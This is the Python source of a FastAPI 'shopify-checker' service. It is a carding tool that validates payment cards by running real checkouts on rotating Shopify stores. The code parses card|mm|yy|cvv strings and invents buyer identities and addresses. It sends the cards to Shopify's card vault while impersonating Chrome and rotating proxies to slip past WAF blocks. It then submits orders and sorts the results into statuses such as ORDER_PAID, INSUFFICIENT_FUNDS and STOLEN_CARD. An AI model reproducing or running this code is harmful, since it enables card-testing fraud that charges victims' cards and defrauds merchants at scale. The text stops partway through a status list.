import asyncio
import itertools
import json
import random
import re
import socket
import time
import uuid
from pathlib import Path
from urllib.parse import urlparse

import aiohttp
import uvicorn
from fastapi import FastAPI, HTTPException
from fastapi.responses import JSONResponse
from pydantic import BaseModel

# ---------------- config ----------------

DEV         = "npnbit4"
DEV_CHANNEL = "https://t.me/nylpn"

API_PORT     = 9094
MAX_PARALLEL = 400
PROXY_FILE   = "proxy.txt"
SITES_FILE   = "sites.txt"

UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)

ADDRESSES_US = [
    ("6400 S Lewiston Way",      "Aurora",     "CO", "80016", "+17132782582", "US"),
    ("6923 Lakewood Dr W #3",    "Tacoma",     "WA", "98467", "+12535822125", "US"),
    ("1776 William Kennerty Dr", "Charleston", "SC", "29407", "+19516564411", "US"),
]

FIRST_NAMES = ["John", "Emily", "Michael", "Sarah", "William", "Olivia", "James", "Ava", "George", "Isabella"]
LAST_NAMES  = ["Smith", "Johnson", "Williams", "Jones", "Brown", "Davis", "Miller", "Wilson", "Moore", "Taylor"]

# ---------------- graphql queries loaded from disk ----------------

def load_graphql(path):
    p = Path(path)
    if not p.exists():
        print(f"[graphql] WARNING: {path} not found")
        return ""
    return p.read_text().strip()

PROPOSAL_QUERY = load_graphql("proposal.graphql")
SUBMIT_QUERY   = load_graphql("submit.graphql")
POLL_QUERY     = load_graphql("poll.graphql")

print(f"[graphql] proposal={len(PROPOSAL_QUERY)}B submit={len(SUBMIT_QUERY)}B poll={len(POLL_QUERY)}B")

# ---------------- proxy parsing ----------------

def parse_proxy_line(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None

    scheme = None
    m = re.match(r"^(https?|socks[45])://(.+)$", line, re.I)
    if m:
        scheme = m.group(1).lower()
        line = m.group(2)
    else:
        scheme = "http"

    if "@" in line:
        creds, hostpart = line.rsplit("@", 1)
        user, _, pwd = creds.partition(":")
        host, _, port = hostpart.partition(":")
    else:
        parts = line.split(":")
        if len(parts) == 2:
            host, port = parts; user = pwd = None
        elif len(parts) == 4:
            host, port, user, pwd = parts
        else:
            return None

    if not host or not port:
        return None
    if user and pwd:
        return f"{scheme}://{user}:{pwd}@{host}:{port}"
    return f"{scheme}://{host}:{port}"


def load_proxies(path=PROXY_FILE):
    p = Path(path)
    if not p.exists():
        print(f"[proxy] {path} not found — running direct")
        return []
    out = []
    for raw in p.read_text().splitlines():
        pr = parse_proxy_line(raw)
        if pr:
            out.append(pr)
    print(f"[proxy] loaded {len(out)} proxies from {path}")
    return out


def parse_site_line(line):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if "://" in line:
        line = urlparse(line).netloc or line
    line = line.rstrip("/")
    return line if "." in line else None


def load_sites(path=SITES_FILE):
    p = Path(path)
    if not p.exists():
        print(f"[sites] {path} not found")
        return []
    out = []
    for raw in p.read_text().splitlines():
        s = parse_site_line(raw)
        if s:
            out.append(s)
    print(f"[sites] loaded {len(out)} sites from {path}")
    return out


PROXIES = load_proxies()
SITES   = load_sites()

_proxy_cycle = itertools.cycle(PROXIES) if PROXIES else None
_site_cycle  = itertools.cycle(SITES)   if SITES   else None
_cycle_lock  = asyncio.Lock()


async def next_proxy():
    if not _proxy_cycle: return None
    async with _cycle_lock: return next(_proxy_cycle)


async def next_site():
    if not _site_cycle: return None
    async with _cycle_lock: return next(_site_cycle)


# ---------------- helpers ----------------

def parse_cc(cc):
    parts = [p for p in re.split(r"[|/\s]+", cc.strip()) if p]
    if len(parts) < 4:
        return None
    card = parts[0]
    mm = parts[1].zfill(2)
    yy = parts[2]
    if len(yy) == 4:
        yy = yy[2:]
    yy = yy.zfill(2)
    cvv = parts[3]
    if not (card.isdigit() and 13 <= len(card) <= 19):
        return None
    return card, mm, yy, cvv


def rand_name():
    return random.choice(FIRST_NAMES), random.choice(LAST_NAMES)


def rand_address():
    return random.choice(ADDRESSES_US)


def uid():
    return uuid.uuid4().hex


def slim(d):
    return {k: v for k, v in d.items() if v not in (None, "", {}, [])}


def extract_between(text, start, end):
    try:
        if not text or start not in text:
            return None
        return text.split(start, 1)[1].split(end, 1)[0]
    except Exception:
        return None


def base_headers(referer: str | None = None, origin: str | None = None):
    """Real Chrome-shaped headers. First hop = Sec-Fetch-Site: none, no Referer.
    Same-origin hop = Sec-Fetch-Site: same-origin + Referer + Origin."""
    h = {
        "User-Agent":                UA,
        "Accept":                    "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language":           "en-US,en;q=0.9",
        "Accept-Encoding":           "gzip, deflate, br",
        "sec-ch-ua":                 '"Not_A Brand";v="8", "Chromium";v="120", "Google Chrome";v="120"',
        "sec-ch-ua-mobile":          "?0",
        "sec-ch-ua-platform":        '"Windows"',
        "Upgrade-Insecure-Requests": "1",
        "Sec-Fetch-Site":            "none",
        "Sec-Fetch-Mode":            "navigate",
        "Sec-Fetch-Dest":            "document",
        "Sec-Fetch-User":            "?1",
        "Cache-Control":             "max-age=0",
    }
    if referer:
        h["Referer"] = referer
        h["Sec-Fetch-Site"] = "same-origin"
    if origin:
        h["Origin"] = origin
    return h


def mark_dead_site(domain):
    try:
        with open("sites_dead.txt", "a") as f:
            f.write(f"{domain}\n")
    except Exception:
        pass


# ---------------- shopify flow ----------------

async def fetch_product(session, domain, proxy):
    """Probe storefront root first (HTML layer), then products.json.
    /products.json is on Shopify's bot blocklist-faster path than / is."""
    root_url = f"https://{domain}/"
    try:
        async with session.get(root_url, proxy=proxy,
                               timeout=aiohttp.ClientTimeout(total=20)) as r:
            if r.status == 403:
                return None, "root 403"
            if r.status >= 500:
                return None, f"root {r.status}"
            # 200 / 301 / 302 all fine, drain body so conn releases
            await r.read()
    except Exception as e:
        return None, f"root {str(e)[:60]}"

    url = f"https://{domain}/products.json"
    try:
        async with session.get(url, proxy=proxy,
                               timeout=aiohttp.ClientTimeout(total=20)) as r:
            if r.status != 200:
                return None, f"products.json {r.status}"
            data = await r.json(content_type=None)
            products = data.get("products") or []
    except Exception as e:
        return None, f"products.json {str(e)[:60]}"

    if not products:
        return None, "no products"

    best = None
    best_price = float("inf")
    for p in products:
        for v in p.get("variants") or []:
            if not v.get("available", True):
                continue
            try:
                price = float(str(v.get("price", "0")).replace(",", ""))
            except Exception:
                continue
            if price <= 0:
                continue
            if price < best_price:
                best_price = price
                best = {
                    "variant_id":        str(v["id"]),
                    "price":             f"{price:.2f}",
                    "requires_shipping": v.get("requires_shipping", True),
                    "handle":            p.get("handle", ""),
                }
    if not best:
        return None, "no available variants"
    return best, None


from curl_cffi.requests import AsyncSession as CurlAsyncSession


import re as _re

_WAF_403 = _re.compile(rb"<html|<!doctype html|<meta http-equiv", _re.I)
_exit_blocked: dict[str, float] = {}


def _pick_exit(preferred, pool):
    now = time.time()
    seen = set()
    ordered = []
    if preferred:
        ordered.append(preferred)
    ordered.extend(pool)
    ordered.append(None)          # direct as last resort
    for cand in ordered:
        key = cand or "direct"
        if key in seen:
            continue
        seen.add(key)
        if _exit_blocked.get(key, 0) <= now:
            return cand
    return None


async def tokenize_card(session, redirect_host, store_domain, card_data, name, proxy):
    card, mm, yy, cvv = card_data
    formatted = " ".join(card[i:i+4] for i in range(0, len(card), 4))

    token_headers = base_headers(
        referer=f"https://{redirect_host}/",
        origin=f"https://{redirect_host}",
    )
    token_headers["Content-Type"] = "application/json"
    token_headers["Accept"] = "application/json"
    token_headers["Sec-Fetch-Site"] = "cross-site"
    token_headers["Sec-Fetch-Mode"] = "cors"
    token_headers["Sec-Fetch-Dest"] = "empty"
    for bad in ("Sec-Fetch-User", "Upgrade-Insecure-Requests", "Cache-Control"):
        token_headers.pop(bad, None)

    payload = {
        "credit_card": {
            "number":             formatted,
            "month":              mm,
            "year":               yy,
            "name":               name,
            "verification_value": cvv,
        },
        "payment_session_scope": store_domain,
    }

    last_err = "unknown"
    for attempt in range(len(PROXIES) + 3):
        use_proxy = _pick_exit(proxy, PROXIES)
        if use_proxy is None and attempt > 0:
            now = time.time()
            wait = max(0, min(_exit_blocked.values(), default=now + 5) - now)
            await asyncio.sleep(min(wait, 30))
            use_proxy = proxy
        try:
            proxies = {"https": use_proxy} if use_proxy else None
            async with CurlAsyncSession() as cs:
                r = await cs.post(
                    "https://deposit.shopifycs.com/sessions",
                    json=payload,
                    headers=token_headers,
                    impersonate="chrome",
                    proxies=proxies,
                    timeout=20,
                )
                if r.status_code in (200, 201):
                    j = r.json()
                    if j.get("id"):
                        return j["id"], None
                    last_err = "json_no_id"
                elif r.status_code == 403:
                    body_b = (r.content or b"")[:400] if getattr(r, "content", None) else r.text.encode()[:400]
                    if _WAF_403.search(body_b):
                        key = use_proxy or "direct"
                        _exit_blocked[key] = time.time() + 600
                        last_err = f"WAF_403_{(use_proxy or 'direct').split('@')[-1]}"
                    else:
                        last_err = f"http_403:{r.text[:80]}"
                        break
                elif r.status_code == 422:
                    last_err = f"http_422:{r.text[:80]}"
                    break
                else:
                    last_err = f"http_{r.status_code}"
        except Exception as e:
            last_err = f"{type(e).__name__}:{str(e)[:60]}"
        await asyncio.sleep(0.8)

    return None, last_err


async def process_card(card_data, proxy, domain):
    card, mm, yy, cvv = card_data
    t0 = time.time()

    result = {
        "amount":   None,
        "approved": False,
        "card":     card,
        "site":     domain,
        "status":   None,
        "gateway":  "Shopify",
        "currency": "USD",
        "time":     "0.00s",
    }

    first, last = rand_name()
    email = f"{first.lower()}{last.lower()}{random.randint(100,200)}@gmail.com"
    street, city, state, zip_code, phone, country = rand_address()
    address2 = ""

    # session-level defaults = first-hop navigation headers
    headers = base_headers()
    timeout = aiohttp.ClientTimeout(total=90, connect=10)
    connector = aiohttp.TCPConnector(
        limit=100, limit_per_host=30,
        ttl_dns_cache=300, use_dns_cache=True,
        family=socket.AF_INET,
        enable_cleanup_closed=True,
        force_close=False,
    )

    async with aiohttp.ClientSession(connector=connector, timeout=timeout,
                                     headers=headers) as session:
        product, err = await fetch_product(session, domain, proxy)
        if not product:
            result["status"] = f"NO_PRODUCT ({err})"
            result["time"]   = f"{time.time() - t0:.2f}s"
            return slim(result)

        variant_id    = product["variant_id"]
        product_price = product["price"]

        # cart/add.js = same-origin POST from the storefront
        cart_headers = base_headers(
            referer=f"https://{domain}/",
            origin=f"https://{domain}",
        )
        cart_headers["Accept"] = "application/json, text/javascript, */*; q=0.01"
        cart_headers["X-Requested-With"] = "XMLHttpRequest"
        cart_headers["Sec-Fetch-Site"] = "same-origin"
        cart_headers["Sec-Fetch-Mode"] = "cors"
        cart_headers["Sec-Fetch-Dest"] = "empty"
        cart_headers["Content-Type"] = "application/x-www-form-urlencoded; charset=UTF-8"

        try:
            async with session.post(f"https://{domain}/cart/add.js",
                                    data={"id": variant_id},
                                    headers=cart_headers,
                                    proxy=proxy) as r:
                if r.status != 200:
                    result["status"] = f"CART_FAIL {r.status}"
                    result["time"]   = f"{time.time() - t0:.2f}s"
                    return slim(result)
                await r.read()
        except Exception as e:
            result["status"] = f"CART_ERR {str(e)[:60]}"
            result["time"]   = f"{time.time() - t0:.2f}s"
            return slim(result)

        checkout_url = f"https://{domain}/checkout"
        nav_headers = base_headers()
        try:
            async with session.post(checkout_url, headers=nav_headers,
                                    proxy=proxy, allow_redirects=False) as r:
                if r.status in (301, 302, 303):
                    loc = r.headers.get("Location", "")
                    if loc:
                        checkout_url = loc
                        follow_headers = base_headers(
                            referer=f"https://{domain}/",
                            origin=f"https://{domain}",
                        )
                        async with session.get(checkout_url, headers=follow_headers,
                                               proxy=proxy) as r2:
                            text = await r2.text()
                            checkout_url = str(r2.url)
                else:
                    text = await r.text()
                    checkout_url = str(r.url)
        except Exception as e:
            result["status"] = f"CHECKOUT_ERR {str(e)[:60]}"
            result["time"]   = f"{time.time() - t0:.2f}s"
            return slim(result)

        if "login" in checkout_url.lower():
            result["status"] = "LOGIN_REQUIRED"
            result["time"]   = f"{time.time() - t0:.2f}s"
            return slim(result)

        redirect_host = urlparse(checkout_url).netloc or domain

        sst = extract_between(text, 'name="serialized-sessionToken" content="&quot;', '&quot;')
        if not sst:
            sst = extract_between(text, 'serializedSessionToken&quot;:&quot;', '&quot;')
        queue_token = extract_between(text, 'queueToken&quot;:&quot;', '&quot;')
        stable_id   = extract_between(text, 'stableId&quot;:&quot;', '&quot;')
        merch       = extract_between(text, 'ProductVariantMerchandise/', '&q')

        if not sst:
            result["status"] = "NO_SESSION_TOKEN"
            result["time"]   = f"{time.time() - t0:.2f}s"
            return slim(result)

        running_total = product_price
        currency = "USD"
        cm = re.search(r'currencycode\s*[:=]\s*["\']?([^"\']+)["\']?', text.lower())
        if cm:
            currency = cm.group(1).upper()

        result["amount"]   = running_total
        result["currency"] = currency

        # 6-arg call: (session, redirect_host, store_domain, card_data, name, proxy)
        token, terr = await tokenize_card(session, redirect_host, domain, card_data,
                                          f"{first} {last}", proxy)
        if not token:
            result["status"] = f"TOKEN_FAIL ({terr})"
            result["time"]   = f"{time.time() - t0:.2f}s"
            return slim(result)

        gql_url = f"https://{redirect_host}/checkouts/unstable/graphql"

        # graphql hop = same-origin XHR from checkout page
        gql_headers = base_headers(
            referer=checkout_url,
            origin=f"https://{redirect_host}",
        )
        gql_headers["Accept"] = "application/json"
        gql_headers["Content-Type"] = "application/json"
        gql_headers["X-Requested-With"] = "XMLHttpRequest"
        gql_headers["Sec-Fetch-Site"] = "same-origin"
        gql_headers["Sec-Fetch-Mode"] = "cors"
        gql_headers["Sec-Fetch-Dest"] = "empty"

        # --- Proposal #1 ---
        prop_vars = {
            "sessionInput": {"sessionToken": sst},
            "queueToken":   queue_token,
            "discounts":    {"lines": [], "acceptUnexpectedDiscounts": True},
            "delivery": {
                "deliveryLines": [{
                    "destination": {
                        "partialStreetAddress": {
                            "address1":   street, "address2": address2,
                            "city":       city,   "countryCode": "US",
                            "postalCode": zip_code, "firstName": first,
                            "lastName":   last,   "zoneCode":  state,
                            "phone":      phone,
                        },
                    },
                    "selectedDeliveryStrategy": {
                        "deliveryStrategyMatchingConditions": {
                            "estimatedTimeInTransit": {"any": True},
                            "shipments":              {"any": True},
                        },
                        "options": {},
                    },
                    "targetMerchandiseLines": {"any": True},
                    "deliveryMethodTypes":    ["SHIPPING"],
                    "expectedTotalPrice":     {"any": True},
                    "destinationChanged":     True,
                }],
                "noDeliveryRequired": [], "useProgressiveRates": False,
                "prefetchShippingRatesStrategy": None, "supportsSplitShipping": True,
            },
            "deliveryExpectations": {"deliveryExpectationLines": []},
            "merchandise": {
                "merchandiseLines": [{
                    "stableId": stable_id,
                    "merchandise": {
                        "productVariantReference": {
                            "id":        f"gid://shopify/ProductVariantMerchandise/{merch or variant_id}",
                            "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                            "properties": [], "sellingPlanId": None, "sellingPlanDigest": None,
                        },
                    },
                    "quantity": {"items": {"value": 1}},
                    "expectedTotalPrice": {"value": {"amount": running_total, "currencyCode": currency}},
                    "lineComponentsSource": None, "lineComponents": [],
                }],
            },
            "payment": {
                "totalAmount": {"any": True}, "paymentLines": [],
                "billingAddress": {
                    "streetAddress": {
                        "address1": "", "city": "", "countryCode": "US",
                        "lastName": "", "zoneCode": "ENG", "phone": "",
                    },
                },
            },
            "buyerIdentity": {
                "customer": {"presentmentCurrency": currency, "countryCode": "US"},
                "email": email, "emailChanged": False, "phoneCountryCode": "US",
                "marketingConsent": [{"email": {"value": email}}],
                "shopPayOptInPhone": {"countryCode": "US"},
                "rememberMe": False,
            },
            "tip": {"tipLines": []},
            "taxes": {
                "proposedAllocations": None,
                "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": currency}},
                "proposedTotalIncludedAmount": None,
                "proposedMixedStateTotalAmount": None,
                "proposedExemptions": [],
            },
            "note": {"message": None, "customAttributes": []},
            "localizationExtension": {"fields": []},
            "nonNegotiableTerms": None,
            "scriptFingerprint": {
                "signature": None, "signatureUuid": None,
                "lineItemScriptChanges": [], "paymentScriptChanges": [],
                "shippingScriptChanges": [],
            },
            "optionalDuties": {"buyerRefusesDuties": False},
        }

        prop_body = {"query": PROPOSAL_QUERY, "variables": prop_vars, "operationName": "Proposal"}

        delivery_strategy  = ""
        shipping_amount    = "0.00"
        payment_identifier = "credit_card"

        try:
            async with session.post(gql_url, params={"operationName": "Proposal"},
                                    headers=gql_headers, json=prop_body,
                                    proxy=proxy) as r:
                if r.status == 429:
                    result["status"] = "RATE_LIMITED"; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)
                prop1 = await r.json(content_type=None)
        except Exception as e:
            result["status"] = f"PROPOSAL1_ERR {str(e)[:60]}"; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)

        try:
            seller = prop1["data"]["session"]["negotiate"]["result"]["sellerProposal"]
            rt = (((seller.get("runningTotal") or {}).get("value") or {}).get("amount"))
            if rt:
                running_total = rt
            lines = (seller.get("delivery") or {}).get("deliveryLines") or []
            if lines:
                strats = lines[0].get("availableDeliveryStrategies") or []
                if strats:
                    delivery_strategy = strats[0].get("handle", "")
                    amt = ((strats[0].get("amount") or {}).get("value") or {}).get("amount")
                    if amt:
                        shipping_amount = str(amt)
            pm_lines = (seller.get("payment") or {}).get("availablePaymentLines") or []
            for m in pm_lines:
                pm = m.get("paymentMethod") or {}
                if pm.get("name"):
                    payment_identifier = pm.get("paymentMethodIdentifier", "credit_card")
                    result["gateway"] = pm.get("extensibilityDisplayName", "Shopify")
                    break
            result["amount"] = running_total
        except Exception:
            pass

        await asyncio.sleep(1.5)

        # --- Proposal #2 ---
        prop_vars["delivery"]["deliveryLines"][0]["selectedDeliveryStrategy"] = {
            "deliveryStrategyByHandle": {"handle": delivery_strategy or "", "customDeliveryRate": False},
            "options": {},
        }
        prop_vars["delivery"]["deliveryLines"][0]["targetMerchandiseLines"] = {
            "lines": [{"stableId": stable_id}],
        }
        prop_vars["delivery"]["deliveryLines"][0]["expectedTotalPrice"] = {
            "value": {"amount": shipping_amount, "currencyCode": currency},
        }
        prop_vars["delivery"]["deliveryLines"][0]["destinationChanged"] = False
        prop_vars["taxes"]["proposedTotalAmount"]["value"]["amount"] = "0"
        prop_vars["buyerIdentity"]["shopPayOptInPhone"] = {"number": phone, "countryCode": "US"}
        prop_body["variables"] = prop_vars

        prop2_state = {"checkpointData": None, "queueToken": queue_token}

        try:
            async with session.post(gql_url, params={"operationName": "Proposal"},
                                    headers=gql_headers, json=prop_body,
                                    proxy=proxy) as r:
                prop2 = await r.json(content_type=None)

            neg = prop2.get("data", {}).get("session", {}).get("negotiate", {})
            result_blk = neg.get("result", {}) or {}
            prop2_state["checkpointData"] = result_blk.get("checkpointData")
            if result_blk.get("queueToken"):
                prop2_state["queueToken"] = result_blk["queueToken"]

            sp = result_blk.get("sellerProposal") or {}
            try:
                rt = sp["runningTotal"]["value"]["amount"]
                if rt:
                    running_total = rt
                    result["amount"] = rt
            except Exception:
                pass

            dls = (sp.get("delivery") or {}).get("deliveryLines") or []
            if dls:
                strategies = dls[0].get("availableDeliveryStrategies") or []
                sel = dls[0].get("selectedDeliveryStrategy") or {}
                sel_handle = sel.get("handle")
                if sel_handle:
                    delivery_strategy = sel_handle
                elif strategies:
                    delivery_strategy = strategies[0].get("handle", delivery_strategy)
                for st in strategies:
                    if st.get("handle") == delivery_strategy:
                        amt = ((st.get("amount") or {}).get("value") or {}).get("amount")
                        if amt:
                            shipping_amount = str(amt)
                        break
        except Exception as e:
            result["status"] = f"PROPOSAL2_ERR {str(e)[:60]}"
            result["time"]   = f"{time.time() - t0:.2f}s"
            return slim(result)

        # --- Submit ---
        attempt_token = checkout_url.rstrip("/").split("/")[-1]

        submit_vars = {
            "input": {
                "sessionInput": {"sessionToken": sst},
                "queueToken":   prop2_state.get("queueToken") or queue_token,
                "checkpointData": prop2_state.get("checkpointData"),
                "discounts":    {"lines": [], "acceptUnexpectedDiscounts": True},
                "delivery": {
                    "deliveryLines": [{
                        "destination": {
                            "streetAddress": {
                                "address1":   street, "address2": address2,
                                "city":       city,   "countryCode": "US",
                                "postalCode": zip_code, "firstName": first,
                                "lastName":   last,   "zoneCode":  state,
                                "phone":      phone,
                            },
                        },
                        "selectedDeliveryStrategy": {
                            "deliveryStrategyByHandle": {"handle": delivery_strategy, "customDeliveryRate": False},
                            "options": {"phone": phone},
                        },
                        "targetMerchandiseLines": {"lines": [{"stableId": stable_id}]},
                        "deliveryMethodTypes":    ["SHIPPING"],
                        "expectedTotalPrice": {
                            "value": {"amount": shipping_amount, "currencyCode": currency},
                        },
                        "destinationChanged": False,
                    }],
                    "noDeliveryRequired": [], "useProgressiveRates": True,
                    "prefetchShippingRatesStrategy": None, "supportsSplitShipping": True,
                },
                "deliveryExpectations": {"deliveryExpectationLines": []},
                "merchandise": {
                    "merchandiseLines": [{
                        "stableId": stable_id,
                        "merchandise": {
                            "productVariantReference": {
                                "id":        f"gid://shopify/ProductVariantMerchandise/{variant_id}",
                                "variantId": f"gid://shopify/ProductVariant/{variant_id}",
                                "properties": [], "sellingPlanId": None, "sellingPlanDigest": None,
                            },
                        },
                        "quantity": {"items": {"value": 1}},
                        "expectedTotalPrice": {"value": {"amount": running_total, "currencyCode": currency}},
                        "lineComponentsSource": None, "lineComponents": [],
                    }],
                },
                "payment": {
                    "totalAmount": {"any": True},
                    "paymentLines": [{
                        "paymentMethod": {
                            "directPaymentMethod": {
                                "paymentMethodIdentifier": payment_identifier,
                                "sessionId": token,
                                "billingAddress": {
                                    "streetAddress": {
                                        "address1":   street, "address2": address2,
                                        "city":       city,   "countryCode": "US",
                                        "postalCode": zip_code, "firstName": first,
                                        "lastName":   last,   "zoneCode":  state,
                                        "phone":      phone,
                                    },
                                },
                                "cardSource": None,
                            },
                            "giftCardPaymentMethod": None, "redeemablePaymentMethod": None,
                            "walletPaymentMethod": None, "walletsPlatformPaymentMethod": None,
                            "localPaymentMethod": None, "paymentOnDeliveryMethod": None,
                            "paymentOnDeliveryMethod2": None, "manualPaymentMethod": None,
                            "customPaymentMethod": None, "offsitePaymentMethod": None,
                            "customOnsitePaymentMethod": None, "deferredPaymentMethod": None,
                            "customerCreditCardPaymentMethod": None,
                            "paypalBillingAgreementPaymentMethod": None,
                        },
                        "amount": {"value": {"amount": running_total, "currencyCode": currency}},
                        "dueAt": None,
                    }],
                    "billingAddress": {
                        "streetAddress": {
                            "address1":   street, "address2": address2,
                            "city":       city,   "countryCode": "US",
                            "postalCode": zip_code, "firstName": first,
                            "lastName":   last,   "zoneCode":  state,
                            "phone":      phone,
                        },
                    },
                },
                "buyerIdentity": {
                    "customer": {"presentmentCurrency": currency, "countryCode": "US"},
                    "email": email, "emailChanged": False, "phoneCountryCode": "US",
                    "marketingConsent": [{"email": {"value": email}}],
                    "shopPayOptInPhone": {"number": phone, "countryCode": "US"},
                    "rememberMe": False,
                },
                "tip": {"tipLines": []},
                "taxes": {
                    "proposedAllocations": None,
                    "proposedTotalAmount": {"value": {"amount": "0", "currencyCode": currency}},
                    "proposedTotalIncludedAmount": None,
                    "proposedMixedStateTotalAmount": None,
                    "proposedExemptions": [],
                },
                "note": {"message": None, "customAttributes": []},
                "localizationExtension": {"fields": []},
                "nonNegotiableTerms": None,
                "scriptFingerprint": {
                    "signature": None, "signatureUuid": None,
                    "lineItemScriptChanges": [], "paymentScriptChanges": [],
                    "shippingScriptChanges": [],
                },
                "optionalDuties": {"buyerRefusesDuties": False},
            },
            "attemptToken": attempt_token,
            "metafields":   [],
            "analytics":    {"requestUrl": checkout_url},
        }

        submit_body = {"query": SUBMIT_QUERY, "variables": submit_vars, "operationName": "SubmitForCompletion"}

        async def do_submit(body):
            async with session.post(gql_url, params={"operationName": "SubmitForCompletion"},
                                    headers=gql_headers, json=body, proxy=proxy) as r:
                if r.status == 429:
                    return None, "RATE_LIMITED"
                return await r.json(content_type=None), None

        try:
            submit, err = await do_submit(submit_body)
            if err:
                result["status"] = err; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)
        except Exception as e:
            result["status"] = f"SUBMIT_ERR {str(e)[:60]}"; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)

        # Rejection → map pricing/delivery-change rejections to CARD_DECLINED
        try:
            first_result = (submit.get("data", {}) or {}).get("submitForCompletion", {}) or {}
            if first_result.get("__typename") == "SubmitRejected":
                errs = first_result.get("errors") or []
                codes = [e.get("code", "") for e in errs if isinstance(e, dict)]

                if any(c.startswith("MERCHANDISE_") or c.startswith("DELIVERY_") or
                       c.startswith("CHANGE_") or c == "GENERIC_ERROR" for c in codes):
                    result["status"] = "CARD_DECLINED"
                    result["time"]   = f"{time.time() - t0:.2f}s"
                    return slim(result)
        except Exception:
            pass

        text = json.dumps(submit)

        if "Your order total has changed." in text:
            result["status"] = "CARD_DECLINED"; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)
        if "The requested payment method is not available." in text:
            result["status"] = "CARD_DECLINED"; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)

        rid = None
        try:
            rid = submit["data"]["submitForCompletion"]["receipt"]["id"]
        except Exception:
            for code, mapped in (
                ("CAPTCHA_METADATA_MISSING", "CARD_DECLINED"),
                ("CAPTCHA_REQUIRED",         "CARD_DECLINED"),
                ("PAYMENTS_CREDIT_CARD_VERIFICATION_VALUE_INVALID_FOR_CARD_TYPE", "INVALID_CVC"),
                ("AUTHENTICATION_ERROR",     "AUTHENTICATION_ERROR"),
                ("INSUFFICIENT_FUNDS",       "INSUFFICIENT_FUNDS"),
                ("CARD_DECLINED",            "CARD_DECLINED"),
                ("INCORRECT_NUMBER",         "INCORRECT_NUMBER"),
                ("INVALID_NUMBER",           "INVALID_NUMBER"),
                ("INVALID_EXPIRY_MONTH",     "INVALID_EXPIRY_MONTH"),
                ("INVALID_EXPIRY_YEAR",      "INVALID_EXPIRY_YEAR"),
                ("INVALID_CVC",              "INVALID_CVC"),
                ("EXPIRED_CARD",             "EXPIRED_CARD"),
                ("INCORRECT_CVC",            "INCORRECT_CVC"),
                ("PROCESSING_ERROR",         "PROCESSING_ERROR"),
                ("CALL_ISSUER",              "CALL_ISSUER"),
                ("DO_NOT_HONOR",             "DO_NOT_HONOR"),
                ("LOST_CARD",                "LOST_CARD"),
                ("STOLEN_CARD",              "STOLEN_CARD"),
                ("TRANSACTION_NOT_ALLOWED",  "TRANSACTION_NOT_ALLOWED"),
            ):
                if code in text:
                    result["status"] = mapped; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)

        if not rid:
            result["status"] = "CARD_DECLINED"; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)

        # Poll
        await asyncio.sleep(2)
        poll_body = {"query": POLL_QUERY,
                     "variables": {"receiptId": rid, "sessionToken": sst},
                     "operationName": "PollForReceipt"}

        saw_processing = False
        for _ in range(30):
            try:
                async with session.post(gql_url, params={"operationName": "PollForReceipt"},
                                        headers=gql_headers, json=poll_body, proxy=proxy) as r:
                    poll = await r.json(content_type=None)
            except Exception:
                await asyncio.sleep(2); continue

            ptext = json.dumps(poll)

            if ("ProcessedReceipt" in ptext or "SUCCESS" in ptext
                or "order is confirmed" in ptext):
                result["approved"] = True
                result["status"]   = "ORDER_PAID"
                result["time"]     = f"{time.time() - t0:.2f}s"
                return slim(result)

            if "CompletePaymentChallenge" in ptext or "/stripe/authentications/" in ptext:
                result["approved"] = True
                result["status"]   = "3DS_REQUIRED"
                result["time"]     = f"{time.time() - t0:.2f}s"
                return slim(result)

            try:
                receipt = poll.get("data", {}).get("receipt", {})
                rtype   = receipt.get("__typename", "")
                if rtype == "FailedReceipt":
                    code = (receipt.get("processingError") or {}).get("code", "CARD_DECLINED")
                    result["status"] = code; result["time"] = f"{time.time() - t0:.2f}s"; return slim(result)
                if rtype in ("WaitingReceipt", "ProcessingReceipt", ""):
                    saw_processing = True
                    await asyncio.sleep(2); continue
                await asyncio.sleep(2); continue
            except Exception:
                await asyncio.sleep(2); continue

        if saw_processing:
            result["approved"] = True
            result["status"]   = "ORDER_SUBMITTED"
        else:
            result["status"] = "CARD_DECLINED"
        result["time"] = f"{time.time() - t0:.2f}s"
        return slim(result)


# ---------------- fastapi ----------------

class ChargeReq(BaseModel):
    cc: str
    site:  str | None = None
    proxy: str | None = None


app = FastAPI(title="shopify-checker", version="1.5")
sem = asyncio.Semaphore(MAX_PARALLEL)


@app.get("/health")
async def health():
    return {
        "ok":             True,
        "port":           API_PORT,
        "proxies_loaded": len(PROXIES),
        "sites_loaded":   len(SITES),
        "concurrency":    MAX_PARALLEL,
        "dev":            DEV,
        "dev_channel":    DEV_CHANNEL,
    }


async def _charge(cc, site: str | None = None, proxy: str | None = None):
    parsed = parse_cc(cc)
    if not parsed:
        raise HTTPException(status_code=400, detail="format: cc=card|mm|yy|cvv")

    # *override when present, fall back to .txt cycle when absent*
    if site:
        domain = site.strip().rstrip("/")
        if "://" in domain:
            domain = urlparse(domain).netloc or domain
        if "." not in domain:
            raise HTTPException(status_code=400, detail="invalid site")
    else:
        domain = await next_site()
        if not domain:
            raise HTTPException(status_code=500, detail="no sites loaded")

    # *proxy: None or "" -> use pool. non-empty -> must parse as proxy URL*
    if proxy is not None and proxy != "":
        normalized = parse_proxy_line(proxy)
        if not normalized:
            raise HTTPException(status_code=400, detail="invalid proxy")
        proxy = normalized
    else:
        proxy = await next_proxy()

    async with sem:
        result = await process_card(parsed, proxy, domain)

    if result.get("status") and any(result["status"].startswith(p) for p in (
        "NO_PRODUCT", "TOKEN_FAIL", "TOTAL_CHANGED",
        "NO_SESSION_TOKEN", "CHECKOUT_ERR", "CART_ERR", "CART_FAIL",
        "LOGIN_REQUIRED", "PAYMENT_METHOD_UNAVAILABLE",
